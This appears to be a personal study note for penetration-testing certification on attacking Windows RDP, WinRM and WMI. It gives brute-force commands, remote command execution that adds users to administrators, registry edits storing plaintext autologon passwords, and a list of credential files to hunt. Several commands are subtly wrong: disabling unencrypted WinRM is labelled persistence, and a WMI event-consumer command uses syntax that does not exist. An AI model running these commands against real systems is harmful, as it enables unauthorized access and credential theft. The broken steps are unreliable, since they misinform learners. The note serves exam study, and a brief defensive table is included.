---
tags:
  - cpts
  - penetration-testing
  - windows-remote-management
date: "2023-10-04"
status: complete
difficulty: intermediate
---

# Windows Remote Management Protocols

> **🎯 Objective:** Understand and exploit common remote management protocols on Windows systems.

---

## 📋 Overview

Windows systems utilize various remote management protocols for system administration, monitoring, and control. These protocols enable IT administrators to manage Windows machines remotely and provide various levels of access and functionality.

**Key Concepts:**
- RDP (Remote Desktop Protocol)
- WinRM (Windows Remote Management)
- WMI (Windows Management Instrumentation)

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -p3389,5985,5986,135 -sV -sC target
```

### Service-Specific Enumeration
```bash
# RDP enumeration
nmap -p3389 --script rdp-enum-encryption target
nmap -p3389 --script rdp-vuln* target

# WinRM enumeration
nmap -p5985,5986 --script http-enum target
nmap -p5985,5986 --script http-auth target

# WMI enumeration
nmap -p135 --script rpc-grind target
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak RDP Authentication | Unauthorized access to systems | High |
| Outdated RDP Versions | Exploitable vulnerabilities | Critical |
| Unencrypted WinRM | Data exposure and man-in-the-middle attacks | Medium |
| Insufficient WMI Permissions | Privilege escalation via WMI | High |

### Misconfiguration Checklist
- [ ] Weak or default passwords for RDP, WinRM, and WMI
- [ ] Open ports (3389, 5985, 5986, 135) exposed to the internet
- [ ] Basic authentication enabled on WinRM over HTTP
- [ ] Insecure WMI configurations allowing unauthorized access

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: RDP Brute Force
```bash
hydra -l administrator -P passwords.txt rdp://target
ncrack -u administrator -P passwords.txt rdp://target
```

### Attack Vector 2: WinRM Command Execution
```bash
crackmapexec winrm target -u username -p password
evil-winrm -i target -u username -p password
Enter-PSSession -ComputerName target -Credential (Get-Credential)
```

### Attack Vector 3: WMI Remote Queries
```bash
wmic /node:target /user:domain\username /password:password computersystem get name
wmic /node:target os get caption,version,installdate
wmic /node:target service get name,startmode,state
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# RDP-based escalation
whoami /all
net localgroup administrators username /add

# WinRM-based escalation
Invoke-Command -ComputerName target -ScriptBlock { whoami }
Invoke-Command -ComputerName target -ScriptBlock { net localgroup administrators username /add }

# WMI-based escalation
wmic /node:target process call create "cmd.exe /c whoami"
```

### Persistence & Lateral Movement
```bash
# RDP persistence
reg add HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon /v AutoAdminLogon /t REG_SZ /d 1 /f
reg add HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon /v DefaultUserName /t REG_SZ /d username /f
reg add HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon /v DefaultPassword /t REG_SZ /d password /f

# WinRM persistence
winrm set winrm/config/service @{AllowUnencrypted="false"}
winrm set winrm/config/client @{TrustedHosts="*"}

# WMI persistence
wmic /node:target /user:domain\username /password:password eventconsumer create "CommandLineTemplate=cmd.exe /c whoami"
```

---

## 🗺️ Exam Mental Model

```text
Windows Remote Management Protocols
├── RDP (3389)
│   ├── Authentication
│   │   └── Network Level Auth
│   ├── Encryption
│   │   └── TLS
│   └── Enumeration
│       └── nmap rdp-enum-encryption
├── WinRM (5985, 5986)
│   ├── Authentication
│   │   └── Kerberos, NTLM, Basic
│   ├── Encryption
│   │   └── SSL/TLS
│   └── Enumeration
│       └── nmap http-enum
└── WMI (135)
    ├── Authentication
    │   └── Windows Auth
    ├── Enumeration
    │   └── nmap rpc-grind
    └── Privilege Escalation
        └── wmic process create
```

> [!SUCCESS] Windows Remote Management Rule of Thumb
> Always prioritize securing remote management protocols with strong authentication and encryption.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| RDP Brute Force | Monitor failed login attempts in event logs | Enable Network Level Authentication, use non-standard ports |
| WinRM Command Execution | Log WinRM activity | Disable WinRM if not needed, restrict trusted hosts |
| WMI Remote Queries | Monitor WMI queries and changes | Restrict WMI permissions, disable WMI if unused |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. RDP uses port 3389 with TLS encryption for secure connections.
> 2. WinRM operates over HTTP/HTTPS on ports 5985 and 5986, respectively.
> 3. WMI runs on dynamic high ports but starts from RPC endpoint mapper (port 135).

---

## 🔗 Related Topics

- [[RDP Security]]
- [[WinRM Configuration]]
- [[WMI Queries]]

---

## 🧪 Practice

- [ ] HTB Room: Windows Remote Management
- [ ] CTF Challenge: RDP Enumeration and Exploitation
- [ ] Reproduce WinRM command execution manually without tools